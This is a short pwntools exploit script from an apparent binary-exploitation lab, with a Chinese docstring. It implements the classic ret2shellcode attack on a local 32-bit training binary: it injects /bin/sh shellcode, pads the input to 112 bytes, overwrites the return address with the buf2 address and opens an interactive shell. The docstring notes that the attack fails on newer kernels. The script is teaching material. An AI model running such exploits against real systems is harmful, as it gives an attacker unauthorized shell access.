#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验2A-2 ret2shellcode —— 课堂经典解法（buf2 版，仅作对照）
在旧内核（<5.8，或无 PT_GNU_STACK 触发 READ_IMPLIES_EXEC 的环境）上，
.bss 随栈一起获得执行权限，strncpy 把 shellcode 拷到 buf2 后直接 ret 到 buf2。
本机内核 6.6 上 .bss 为 rw-，运行会 SIGSEGV —— 这正是报告里讨论的
“老赛题与新内核防护差异”。可用 exp.py 的栈上 shellcode 方案替代。
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

io = process('./ret2shellcode')
buf2 = 0x804a080
shellcode = asm(shellcraft.sh())
assert len(shellcode) < 100 and b'\x00' not in shellcode

io.recvuntil(b'!!!\n')
io.sendline(shellcode.ljust(112, b'\x90') + p32(buf2))
io.sendline(b'echo CLASSIC_PWNED; id')
io.interactive()